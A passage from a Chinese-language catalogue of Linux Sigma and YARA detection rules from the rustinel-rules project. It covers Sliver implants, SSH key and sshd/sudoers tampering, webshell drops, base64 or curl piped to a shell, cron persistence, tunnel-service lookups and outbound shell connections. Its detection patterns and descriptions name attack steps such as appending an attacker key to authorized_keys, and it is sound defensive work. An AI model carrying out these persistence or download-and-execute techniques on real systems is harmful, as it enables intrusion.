        RealUserId: "0"
    - reason: "ordinary user shell"
      fields:
        Image: "/bin/bash"
        EffectiveUserId: "1000"
        RealUserId: "1000"
    - reason: "non-shell binary running with effective root"
      fields:
        Image: "/usr/bin/passwd"
        EffectiveUserId: "0"
        RealUserId: "1000"
    - reason: "su to root via dash"
      fields:
        Image: "/bin/dash"
        EffectiveUserId: "0"
        RealUserId: "0"
```

## 10. Sliver Implant

| 项 | 内容 |
|----|------|
| 引擎 | YARA |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1219 |

### 页面原文

Detects Sliver C2 implant artifacts (sliverpb protobuf package, RPC and transport markers) in Linux ELF images. Requires a package marker plus an RPC/message marker. Static match only: packed or garble-obfuscated Go implants will not match.

### 说明

在 Linux ELF 映像里检测 Sliver C2 植入体痕迹：sliverpb protobuf 包，加上 RPC 和传输标记。需要包标记，再加一个 RPC 或消息标记。只做静态匹配。加壳的，或用 garble 混淆的 Go 植入体，不会匹配。

### 使用场景

- 场景：磁盘上未加壳的 Sliver ELF。
- 命中条件：YARA 同时看到包标记和 RPC/消息标记。
- 不覆盖：加壳或 garble。不证明已经运行。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/yara/linux/lnx_susp_sliver_implant.yar`。下面是该文件全文，检测逻辑在 `condition` 段。

```yara
rule lnx_susp_sliver_implant
{
    meta:
        id = "yara-lnx-sliver-implant"
        description = "Detects Sliver C2 implant artifacts (sliverpb protobuf package, RPC and transport markers) in Linux ELF images. Requires a package marker plus an RPC/message marker. Static match only: packed or garble-obfuscated Go implants will not match."
        author = "rustinel-rules"
        date = "2026-07-09"
        reference = "https://attack.mitre.org/software/S0633/"
        software = "S0633"
        attack = "T1219"
        level = "high"
        severity = "high"
        os = "linux"
        telemetry = "file_scan"
        expected_false_positive_level = "low"
        test_status = "atomic"

    strings:
        // Go package / module paths compiled into the implant.
        $pkg1 = "sliverpb" ascii nocase
        $pkg2 = "bishopfox/sliver" ascii nocase
        $pkg3 = "sliver/protobuf" ascii nocase
        // Implant RPC and message types.
        $rpc1 = "SliverRPC" ascii nocase
        $rpc2 = ".(*Sliver" ascii
        $rpc3 = "GetReconfigureReq" ascii

    condition:
        uint32(0) == 0x464c457f and filesize < 100MB and
        // A package marker alone also matches Sliver client or server tooling and
        // research binaries; require an independent RPC/message marker as well.
        any of ($pkg*) and any of ($rpc*)
}
```

## 11. SSH authorized_keys Written

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1098.004 |

### 页面原文

Detects a write to an SSH authorized_keys file, a common persistence and remote-access technique that lets an attacker log in with their own key. Rustinel reports a create, a rename onto the file, and an open for write (`O_WRONLY`, `O_RDWR`, `O_TRUNC`, `O_APPEND`) on `file_event`, so an in-place `echo key >> authorized_keys` is observed as well as a rewritten file.

### 说明

检测对 SSH `authorized_keys` 文件的写入。这是常见的持久化和远程访问手法，攻击者可以用自己的密钥登录。Rustinel 会报告：创建、重命名到这个文件之上，以及 `file_event` 上的写打开（`O_WRONLY`、`O_RDWR`、`O_TRUNC`、`O_APPEND`）。因此原地 `echo key >> authorized_keys` 和整文件重写都能看见。

### 使用场景

- 场景：写入 SSH 公钥，留下可登录的钥匙。
- 命中条件：创建、覆盖式重命名，或带写标志的 open。
- 覆盖：追加（`>>`）和重写都在内。
- 原文没有写排除包管理器或 `ssh-copy-id`。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_ssh_authorized_keys.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: SSH authorized_keys Written
id: 1b2c3d4e-5f60-4172-9b83-0c1d2e3f4a51
status: experimental
description: >
  Detects a write to an SSH authorized_keys file, a common persistence and
  remote-access technique that lets an attacker log in with their own key.
  Rustinel reports a create, a rename onto the file, and an open for write
  (`O_WRONLY`, `O_RDWR`, `O_TRUNC`, `O_APPEND`) on `file_event`, so an in-place
  `echo key >> authorized_keys` is observed as well as a rewritten file.
references:
  - https://attack.mitre.org/techniques/T1098/004/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-08
tags:
  - attack.persistence
  - attack.lateral-movement
  - attack.t1098.004
logsource:
  category: file_event
  product: linux
detection:
  selection:
    TargetFilename|endswith:
      - '/authorized_keys'
      - '/authorized_keys2'
  filter_pkg:
    Image|re: '^/(usr/)?s?bin/(dpkg|rpm|dnf|yum|apt|apt-get)$'
  condition: selection and not filter_pkg
falsepositives:
  - Legitimate key provisioning via ssh-copy-id or configuration management.
  - Package installs that seed keys; the package-manager writer filter handles the bulk.
level: high
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: low
  test_status: atomic
```

## 12. SSH Daemon Configuration Tampering

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1098.004 T1562.001 |

### 页面原文

Detects a write to OpenSSH daemon configuration files by anything other than a package manager. Attackers modify sshd_config or drop-ins to weaken authentication, enable root login, or keep remote access after compromising a Linux host.

### 说明

检测包管理器以外的任何写入 OpenSSH 守护进程配置。攻击者改 `sshd_config` 或 drop-in，用来削弱认证、打开 root 登录，或在攻破主机后保留远程访问。

### 使用场景

- 场景：篡改 sshd，放宽登录或保住远程入口。
- 命中条件：非包管理器写入 sshd 配置或 drop-in。
- 不覆盖：包管理器的写入。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_sshd_config_tamper.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: SSH Daemon Configuration Tampering
id: 9ac8732e-1818-4cda-89ac-01ca08a7b836
status: experimental
description: >
  Detects a write to OpenSSH daemon configuration files by anything other than a
  package manager. Attackers
  modify sshd_config or drop-ins to weaken authentication, enable root login, or
  keep remote access after compromising a Linux host.
references:
  - https://attack.mitre.org/techniques/T1098/004/
  - https://attack.mitre.org/techniques/T1562/001/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-08
tags:
  - attack.persistence
  - attack.defense-evasion
  - attack.lateral-movement
  - attack.t1098.004
  - attack.t1562.001
logsource:
  category: file_event
  product: linux
detection:
  selection_file:
    TargetFilename|endswith: '/etc/ssh/sshd_config'
  selection_dropin:
    TargetFilename|contains: '/etc/ssh/sshd_config.d/'
  filter_pkg:
    Image|re: '^/(usr/)?s?bin/(dpkg|rpm|dnf|yum|apt|apt-get)$'
  condition: (selection_file or selection_dropin) and not filter_pkg
falsepositives:
  - Legitimate SSH hardening, package upgrades and configuration management.
level: high
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: low
  test_status: atomic
```

## 13. Sudoers Configuration Tampering

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1548.003 |

### 页面原文

Detects a write to /etc/sudoers or a drop-in file under /etc/sudoers.d/ by anything other than a package manager, used by attackers to grant passwordless or unauthorized privilege escalation.

### 说明

检测包管理器以外的任何写入 `/etc/sudoers`，或 `/etc/sudoers.d/` 下的 drop-in。攻击者用来授予免密或不被授权的提权。

### 使用场景

- 场景：改 sudoers，取得免密或额外提权。
- 命中条件：非包管理器写入 sudoers 或 sudoers.d。
- 不覆盖：包管理器的写入。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_sudoers_tamper.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Sudoers Configuration Tampering
id: 2c3d4e5f-6071-4283-8c94-1d2e3f4a5b62
status: experimental
description: >
  Detects a write to /etc/sudoers or a drop-in file under /etc/sudoers.d/ by
  anything other than a package manager, used by attackers to grant passwordless or unauthorized
  privilege escalation.
references:
  - https://attack.mitre.org/techniques/T1548/003/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-08
tags:
  - attack.privilege-escalation
  - attack.persistence
  - attack.t1548.003
logsource:
  category: file_event
  product: linux
detection:
  selection_file:
    TargetFilename|endswith: '/etc/sudoers'
  selection_dir:
    TargetFilename|contains: '/etc/sudoers.d/'
  filter_pkg:
    Image|re: '^/(usr/)?s?bin/(dpkg|rpm|dnf|yum|apt|apt-get)$'
  condition: (selection_file or selection_dir) and not filter_pkg
falsepositives:
  - Package installations and configuration management that add sudoers drop-ins.
level: high
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: low
  test_status: atomic
```

## 14. Webshell Written by Web-Server Process

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | High（高） |
| 平台 | Linux |
| ATT&CK | T1505.003 |

### 页面原文

Detects a web-server or application-server process (nginx, apache, httpd, php-fpm, php, tomcat, java) writing a server-side script file (.php, .jsp, .war and friends). Webshells remain the number-one Linux initial-access persistence after an exploited web application; this is drop-time detection complementing the use-time "web server spawns shell" rule.

### 说明

检测 Web 服务器或应用服务器进程写入服务端脚本。进程包括 nginx、apache、httpd、php-fpm、php、tomcat、java；文件包括 `.php`、`.jsp`、`.war` 一类。Web 应用被利用之后，Webshell 仍是 Linux 上最常见的初始访问持久化。这是落地时的检测，和「Web 服务器拉起 shell」那条使用时的检测互补。

### 使用场景

- 场景：被攻破的 Web 进程把 webshell 写到磁盘。
- 命中条件：上述进程写入服务端脚本扩展名。
- 不覆盖：不是这些进程写的文件；也不表示脚本已经被请求执行。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_webshell_write.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Webshell Written by Web-Server Process
id: e96a9b85-26f6-4251-a26b-361d4b6761ef
status: experimental
description: >
  Detects a web-server or application-server process (nginx, apache, httpd,
  php-fpm, php, tomcat, java) writing a server-side script file (.php, .jsp, .war
  and friends). Webshells remain the number-one Linux initial-access persistence
  after an exploited web application; this is drop-time detection complementing
  the use-time "web server spawns shell" rule.
references:
  - https://attack.mitre.org/techniques/T1505/003/
author: rustinel-rules
date: 2026-07-09
modified: 2026-10-01
tags:
  - attack.persistence
  - attack.t1505.003
logsource:
  category: file_event
  product: linux
detection:
  selection_writer:
    Image|endswith:
      - '/nginx'
      - '/apache2'
      - '/httpd'
      - '/java'
  selection_writer_php:
    # php, php-fpm and php-cgi, including the versioned names Debian and
    # Ubuntu install (php8.2, php-fpm8.2).
    Image|re: '/php(-fpm|-cgi)?[0-9.]*$'
  selection_script:
    TargetFilename|endswith:
      - '.php'
      - '.php5'
      - '.phtml'
      - '.jsp'
      - '.jspx'
      - '.war'
      - '.asp'
      - '.aspx'
  condition: 1 of selection_writer* and selection_script
falsepositives:
  - CMS plugin installs and cache writers (WordPress); document webroot cache-path
    filters per environment.
level: high
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "TargetFilename"
      guidance: "Document webroot cache and upload paths (WordPress, Drupal) per environment and exclude them with a startswith filter."
    - surface: "Image"
      guidance: "Exclude deployment processes that legitimately write .php or .war files."
  negatives:
    - reason: "nginx writing a cache file"
      fields:
        Image: "/usr/sbin/nginx"
        TargetFilename: "/var/cache/nginx/proxy_temp/0001"
    - reason: "php-fpm saving an uploaded image"
      fields:
        Image: "/usr/sbin/php-fpm8.2"
        TargetFilename: "/var/www/uploads/photo.jpg"
    - reason: "a non-web process writing a script"
      fields:
        Image: "/usr/bin/vim"
        TargetFilename: "/var/www/html/index.php"
    - reason: "java writing a log"
      fields:
        Image: "/usr/bin/java"
        TargetFilename: "/var/log/tomcat/catalina.out"
```

## 15. Base64-Decode Piped to Shell

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1027 T1059.004 |

### 页面原文

Detects a command line that base64-decodes content and pipes the result straight into a shell, the standard obfuscation wrapper of cryptominer droppers and botnet installers (Kinsing, TeamTNT lineage). Complements the download-pipe-shell rule.

### 说明

检测把内容做 base64 解码后直接管道送进 shell 的命令行。这是挖矿投递器和僵尸网络安装器（Kinsing、TeamTNT 一系）的标准混淆包装。它和「下载并管道进 shell」那条互补。

### 使用场景

- 场景：安装脚本把 base64 载荷解码后立刻交给 shell。
- 命中条件：命令行里解码并且管道进入 shell。
- 不覆盖：只解码、不送进 shell。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_base64_pipe_shell.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Base64-Decode Piped to Shell
id: d24c4943-3e22-481f-99ee-ca631b8a77af
status: experimental
description: >
  Detects a command line that base64-decodes content and pipes the result
  straight into a shell, the standard obfuscation wrapper of cryptominer droppers
  and botnet installers (Kinsing, TeamTNT lineage). Complements the
  download-pipe-shell rule.
references:
  - https://attack.mitre.org/techniques/T1027/
  - https://attack.mitre.org/techniques/T1059/004/
author: rustinel-rules
date: 2026-07-09
modified: 2026-10-08
tags:
  - attack.defense-evasion
  - attack.execution
  - attack.t1027
  - attack.t1059.004
logsource:
  category: process_creation
  product: linux
detection:
  # The decode flag must belong to base64 and the shell must be the very next
  # stage of the same pipeline: `base64 -d | sh`, `base64 --decode | /bin/bash -s`.
  # A -d on another command, or a shell elsewhere in the line, does not match.
  selection:
    CommandLine|re: 'base64(\s+[^|;&]*)?\s(-[a-zA-Z]*[dD][a-zA-Z]*|--decode)(\s[^|;&]*)?\|\s*(\S*/)?(ba|da|z|k)?sh([\s;&|)"'']|$)'
  condition: selection
falsepositives:
  - CI systems occasionally decode and run build steps this way.
level: medium
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "ParentImage"
      guidance: "Exclude CI runners that decode and run build steps this way."
    - surface: "CommandLine"
      guidance: "The pipeline must end in a shell as the very next stage; decode-to-file and decode-to-another-tool never match."
  negatives:
    - reason: "decoding to a file"
      fields:
        Image: "/usr/bin/bash"
        CommandLine: "bash -c 'base64 -d payload.b64 > out.bin'"
    - reason: "encoding, not decoding"
      fields:
        Image: "/usr/bin/bash"
        CommandLine: "bash -c 'echo hello | base64'"
    - reason: "decode piped to a decompressor"
      fields:
        Image: "/usr/bin/bash"
        CommandLine: "bash -c 'base64 -d p.b64 | gunzip > out'"
```

## 16. Cron Job Persistence

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1053.003 |

### 页面原文

Detects creation of cron entries in system cron directories or user crontab spools, a classic scheduled-task persistence mechanism. Package installs also drop cron files, so intended for the Advanced tier with tuning.

### 说明

检测在系统 cron 目录或用户 crontab 池里创建 cron 条目。这是经典的计划任务持久化。软件包安装也会放下 cron 文件，所以这条打算放在 Advanced 层，并需要调优。

### 使用场景

- 场景：用 cron 做持久化。
- 命中条件：系统 cron 目录或用户 crontab 池里出现新条目。
- 噪声：装包也会写 cron。原文定为 Advanced，要调优，不适合不筛选就当高置信告警。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/file_event_lnx_cron_persistence.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Cron Job Persistence
id: 4e5f6071-8293-44a5-8eb6-3f4a5b6c7d84
status: experimental
description: >
  Detects creation of cron entries in system cron directories or user crontab
  spools, a classic scheduled-task persistence mechanism. Package installs also
  drop cron files, so intended for the Advanced tier with tuning.
references:
  - https://github.com/Karib0u/rustinel/issues/686
  - https://attack.mitre.org/techniques/T1053/003/
author: rustinel-rules
date: 2026-06-04
modified: 2026-10-02
tags:
  - attack.persistence
  - attack.execution
  - attack.t1053.003
logsource:
  category: file_event
  product: linux
detection:
  selection_dir:
    TargetFilename|contains:
      - '/etc/cron.d/'
      - '/etc/cron.daily/'
      - '/etc/cron.hourly/'
      - '/etc/cron.weekly/'
      - '/etc/cron.monthly/'
      - '/var/spool/cron/'
  selection_file:
    TargetFilename|endswith: '/etc/crontab'
  filter_container_unpack:
    Image|re: '^/usr/(local/)?s?bin/(containerd|dockerd)$'
    TargetFilename|startswith:
      - '/var/lib/containerd/'
      - '/var/lib/docker/'
  condition: (selection_dir or selection_file) and not filter_container_unpack
falsepositives:
  - Image unpacking under custom runtime storage paths or by other runtimes.
  - Package installation and legitimate scheduled administrative tasks.
level: medium
rustinel:
  telemetry:
    - file_event
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "Image"
      guidance: "Exclude configuration-management agents and package managers that maintain cron entries."
    - surface: "TargetFilename"
      guidance: "Narrow to /var/spool/cron and /etc/cron.d on hosts where scheduled jobs are expected only from change tickets."
    - surface: "filter_container_unpack"
      guidance: "Extend the startswith list when container runtimes use a custom storage root."
  negatives:
    - reason: "containerd unpacking an image layer that ships a cron file"
      fields:
        Image: "/usr/bin/containerd"
        TargetFilename: "/var/lib/containerd/io.containerd.snapshotter.v1.overlayfs/snapshots/12/fs/etc/cron.d/logrotate"
    - reason: "dockerd extracting a layer under its storage root"
      fields:
        Image: "/usr/bin/dockerd"
        TargetFilename: "/var/lib/docker/overlay2/ab12/diff/etc/crontab"
    - reason: "cron access control file that does not schedule anything"
      fields:
        Image: "/usr/bin/vim"
        TargetFilename: "/etc/cron.allow"
    - reason: "a crontab backup in a home directory"
      fields:
        Image: "/usr/bin/cp"
        TargetFilename: "/home/alice/etc/crontab.bak"
```

## 17. DNS Query to Tunnel Service (Linux)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1090 T1572 |

### 页面原文

Detects a DNS lookup for a public tunnelling or reverse-proxy service (ngrok, Cloudflare quick tunnels, serveo, localtunnel, pinggy, bore). These services publish an internal host or a reverse shell under a throwaway public name and are a common way to expose C2, exfiltrate data or reach a foothold through a firewall. The query shows the name was resolved, not that traffic followed; developers legitimately use these services, so scope the rule to hosts where that is not expected.

### 说明

检测对公共隧道或反向代理服务的 DNS 查询。名字包括 ngrok、Cloudflare quick tunnel、serveo、localtunnel、pinggy、bore。这些服务用一次性公共名字把内部主机或反弹 shell 公布出去，常用来暴露 C2、把数据传出去，或穿过防火墙碰到已有据点。查询只说明这个名字被解析了，不说明后面真有流量。开发者会合法使用这些服务，所以应把规则限定在不该出现它们的主机上。

### 使用场景

- 场景：用公共隧道服务做 C2、外传或把内网主机暴露出去。
- 命中条件：DNS 查询打到上述服务的名字。
- 不覆盖：不证明解析之后有连接。开发者机器上会合法出现，需要按主机收窄。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/dns_query_lnx_susp_tunnel_service.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: DNS Query to Tunnel Service (Linux)
id: 300f4d0e-79ef-4c53-9461-7b3f4e468537
status: experimental
description: >
  Detects a DNS lookup for a public tunnelling or reverse-proxy service (ngrok,
  Cloudflare quick tunnels, serveo, localtunnel, pinggy, bore). These services
  publish an internal host or a reverse shell under a throwaway public name and
  are a common way to expose C2, exfiltrate data or reach a foothold through a
  firewall. The query shows the name was resolved, not that traffic followed;
  developers legitimately use these services, so scope the rule to hosts where
  that is not expected.
references:
  - https://attack.mitre.org/techniques/T1572/
  - https://attack.mitre.org/techniques/T1090/
author: rustinel-rules
date: 2026-10-08
tags:
  - attack.command-and-control
  - attack.t1572
  - attack.t1090
logsource:
  category: dns_query
  product: linux
detection:
  selection:
    QueryName|endswith:
      - '.ngrok.io'
      - '.ngrok.app'
      - '.ngrok.dev'
      - '.ngrok-free.app'
      - '.ngrok-free.dev'
      - '.trycloudflare.com'
      - '.serveo.net'
      - '.loca.lt'
      - '.pinggy.io'
      - '.pinggy.link'
      - '.bore.pub'
  condition: selection
falsepositives:
  - Developers and QA staff exposing local services for demos or webhooks. Add
    an Image or host filter for the teams that do.
level: medium
rustinel:
  telemetry:
    - dns_query
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "Image"
      guidance: "Exclude the developer tooling (an ngrok or cloudflared client) on hosts where exposing local services is approved."
    - surface: "QueryName"
      guidance: "Drop a vendor-owned tunnel domain only when the organisation runs its own account on that service."
  negatives:
    - reason: "ordinary developer site"
      fields:
        QueryName: "api.github.com"
        Image: "/usr/bin/curl"
    - reason: "the tunnel vendor's marketing site, not a tunnel host"
      fields:
        QueryName: "ngrok.com"
        Image: "/usr/bin/curl"
    - reason: "lookalike suffix that is not a subdomain"
      fields:
        QueryName: "notngrok.io"
        Image: "/usr/bin/curl"
    - reason: "another quick-tunnel brand's docs host"
      fields:
        QueryName: "docs.pinggy.com"
        Image: "/usr/bin/curl"
```

## 18. Linux Download and Execute Piped to Shell

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1059.004 T1105 |

### 页面原文

Detects shell command lines that fetch remote content with curl or wget and pipe it directly into an interpreter. This is common in malware staging and opportunistic Linux server compromise, but also appears in legitimate installer one-liners, so it belongs in Advanced.

### 说明

检测 shell 命令行用 curl 或 wget 取回远程内容，并直接管道进解释器。恶意软件落地和机会主义的服务器入侵里很常见，但合法的安装一行命令也是这样，所以放在 Advanced。

### 使用场景

- 场景：下载后立刻执行，常见于投递和批量入侵。
- 命中条件：curl 或 wget 的输出被管道送进解释器。
- 噪声：合法安装脚本同样命中。原文定为 Advanced。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/proc_creation_lnx_download_pipe_shell.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Linux Download and Execute Piped to Shell
id: 94fb53c7-debd-4287-99e4-6eb0ba923731
status: experimental
description: >
  Detects shell command lines that fetch remote content with curl or wget and
  pipe it directly into an interpreter. This is common in malware staging and
  opportunistic Linux server compromise, but also appears in legitimate
  installer one-liners, so it belongs in Advanced.
references:
  - https://attack.mitre.org/techniques/T1059/004/
  - https://attack.mitre.org/techniques/T1105/
author: rustinel-rules
date: 2026-06-04
tags:
  - attack.execution
  - attack.command-and-control
  - attack.t1059.004
  - attack.t1105
logsource:
  category: process_creation
  product: linux
detection:
  selection_shell:
    Image|endswith:
      - '/bash'
      - '/sh'
      - '/zsh'
      - '/dash'
  selection_download:
    CommandLine|contains:
      - 'curl '
      - 'wget '
      - 'fetch '
  selection_pipe:
    # The interpreter is the pipe target as a whole word, optionally behind
    # sudo or env. `| sh` must not match `| shasum` or `| sha256sum`.
    CommandLine|re: '\|\s*(sudo\s+(-\S+\s+)*|env\s+)?(/\S*/)?((ba|z|da)?sh|python[0-9.]*|perl[0-9.]*)(\s|$|[;&)''"])'
  condition: selection_shell and selection_download and selection_pipe
falsepositives:
  - Legitimate software bootstrap scripts and administrative install one-liners.
level: medium
rustinel:
  telemetry:
    - process_creation
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "ParentImage"
      guidance: "Exclude CI runners and provisioning agents whose bootstrap steps legitimately pipe a download into a shell."
    - surface: "CommandLine"
      guidance: "Allowlist the vendor install hosts your fleet uses (a URL prefix) instead of suppressing the rule."
  negatives:
    - reason: "download piped to a checksum tool, not a shell"
      fields:
        Image: "/usr/bin/bash"
        CommandLine: "bash -c 'curl -fsSL https://example.test/a.tgz | sha256sum'"
    - reason: "download written to disk, nothing executed"
      fields:
        Image: "/usr/bin/bash"
        CommandLine: "bash -c 'curl -fsSL https://example.test/a.tgz -o /tmp/a.tgz'"
    - reason: "download piped to tar"
      fields:
        Image: "/usr/bin/bash"
        CommandLine: "bash -c 'wget -qO- https://example.test/a.tgz | tar xz -C /opt'"
    - reason: "shell piping local data with no download"
      fields:
        Image: "/usr/bin/bash"
        CommandLine: "bash -c 'cat install.sh | sh'"
```

## 19. Outbound Network Connection from Shell Binary

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1059.004 |

### 页面原文

Detects an outbound connection initiated by a shell binary (bash, sh, dash, zsh, ksh) to a public address. This is the enrichment-race safety net: a reverse shell whose /proc/<pid>/cmdline read loses the race is invisible to the command-line reverse-shell rules, but its socket is not. Requires Initiated=true so accepted connections (reported on rustinel 1.6.0+ with the fexit tier) cannot match. The event proves only that a shell process opened a connection to a non-private, non-reserved destination; it does not prove the protocol, any data transfer, or command and control. Linux drops refused connects and IPv4 loopback / ::1 in the kernel, so failed attempts are not seen. Add legitimate public endpoints to the non-public filter as tuning.

### 说明

检测 shell 二进制向公网地址发起的出站连接。shell 包括 bash、sh、dash、zsh、ksh。这是富化竞赛的安全网：反弹 shell 若在读 `/proc/<pid>/cmdline` 时输了竞赛，命令行规则看不见它，套接字还在。要求 `Initiated=true`，这样 rustinel 1.6.0 起由 fexit 层上报的 accepted connection 不能匹配。事件只证明一个 shell 进程向非私有、非保留地址打开了连接，不证明协议、有没有传输数据，也不证明是 C2。Linux 在内核里丢掉被拒绝的 connect，以及 IPv4 回环和 `::1`，失败尝试看不见。合法的公网端点应加进「非公网」过滤里做调优。

### 使用场景

- 场景：shell 自己向外连，用来兜住命令行没采到的反弹 shell。
- 命中条件：上述 shell 向公网地址发起连接，且 `Initiated=true`。
- 依赖：原文写 1.6.0 起 fexit 会上报 accepted connection，本条用 `Initiated=true` 把它们排除。
- 不覆盖：不证明协议、传输或 C2。被拒绝的连接、IPv4 回环和 `::1` 在内核里被丢掉。

### 检测语法

规则文件来自 [Karib0u/rustinel-rules](https://github.com/Karib0u/rustinel-rules) `7ab0082`（2026-11-10），路径 `rules/sigma/linux/net_connection_lnx_shell_outbound.yml`。下面是该文件全文，检测逻辑在 `detection` 段。

```yaml
title: Outbound Network Connection from Shell Binary
id: d0c6216e-881c-408f-8e72-0a466522306b
status: experimental
description: >
  Detects an outbound connection initiated by a shell binary (bash, sh, dash,
  zsh, ksh) to a public address. This is the enrichment-race safety net: a
  reverse shell whose /proc/<pid>/cmdline read loses the race is invisible to
  the command-line reverse-shell rules, but its socket is not. Requires
  Initiated=true so accepted connections (reported on rustinel 1.6.0+ with the
  fexit tier) cannot match. The event proves only that a shell process opened
  a connection to a non-private, non-reserved destination; it does not prove
  the protocol, any data transfer, or command and control. Linux drops refused
  connects and IPv4 loopback / ::1 in the kernel, so failed attempts are not
  seen. Add legitimate public endpoints to the non-public filter as tuning.
references:
  - https://attack.mitre.org/techniques/T1059/004/
author: rustinel-rules
date: 2026-07-09
tags:
  - attack.execution
  - attack.t1059.004
logsource:
  category: network_connection
  product: linux
detection:
  selection:
    Initiated: 'true'
    Image|endswith:
      - '/bash'
      - '/sh'
      - '/dash'
      - '/zsh'
      - '/ksh'
  filter_nonpublic:
    DestinationIp|cidr:
      - '0.0.0.0/8'
      - '10.0.0.0/8'
      - '100.64.0.0/10'
      - '127.0.0.0/8'
      - '169.254.0.0/16'
      - '172.16.0.0/12'
      - '192.0.0.0/24'
      - '192.0.2.0/24'
      - '192.168.0.0/16'
      - '198.18.0.0/15'
      - '198.51.100.0/24'
      - '203.0.113.0/24'
      - '224.0.0.0/4'
      - '240.0.0.0/4'
      - '::/128'
      - '::1/128'
      - '::ffff:0.0.0.0/104'
      - '::ffff:10.0.0.0/104'
      - '::ffff:127.0.0.0/104'
      - '::ffff:169.254.0.0/112'
      - '::ffff:172.16.0.0/108'
      - '::ffff:192.168.0.0/112'
      - '100::/64'
      - '2001:db8::/32'
      - 'fc00::/7'
      - 'fe80::/10'
      - 'ff00::/8'
  condition: selection and not filter_nonpublic
falsepositives:
  - Provisioning scripts that use /dev/tcp health checks against public
    endpoints; the CIDR filter is the tuning surface.
level: medium
rustinel:
  telemetry:
    - network_connection
  expected_false_positive_level: medium
  test_status: atomic
  tuning:
    - surface: "filter_nonpublic"
      guidance: "Add the CIDRs of internal proxies, package mirrors and monitoring endpoints that scripts reach over /dev/tcp."
    - surface: "Image"
      guidance: "Exclude a specific provisioning shell by full path only when it is a known health-check runner."
  negatives:
    - reason: "shell connecting to a private RFC 1918 address"
      fields:
        Image: "/usr/bin/bash"
        DestinationIp: "10.0.0.5"
        DestinationPort: "22"
        Initiated: true
    - reason: "shell connecting to loopback"
      fields:
        Image: "/usr/bin/bash"
        DestinationIp: "127.0.0.1"
        DestinationPort: "5432"
        Initiated: true
    - reason: "inbound connection accepted by a shell"
      fields:
        Image: "/usr/bin/bash"
        DestinationIp: "8.8.8.8"
        DestinationPort: "443"
        Initiated: false
    - reason: "a browser-class client reaching a public address"
      fields:
        Image: "/usr/bin/curl"
        DestinationIp: "8.8.8.8"
        DestinationPort: "443"
        Initiated: true
```

## 20. Security Service Stop (auditd / AppArmor / SELinux / EDR)

| 项 | 内容 |
|----|------|
| 引擎 | Sigma |
| 级别 | Medium（中） |
| 平台 | Linux |
| ATT&CK | T1562.001 |

### 页面原文

Detects stopping, disabling or masking of a Linux security service via systemctl (auditd, apparmor, and common EDR agents), or disabling SELinux enforcement via setenforce 0. This is the first move of TeamTNT-style cloud and cryptomining intrusions. The service list is the tuning surface, mirroring the Windows security-service-stop rule.

### 说明

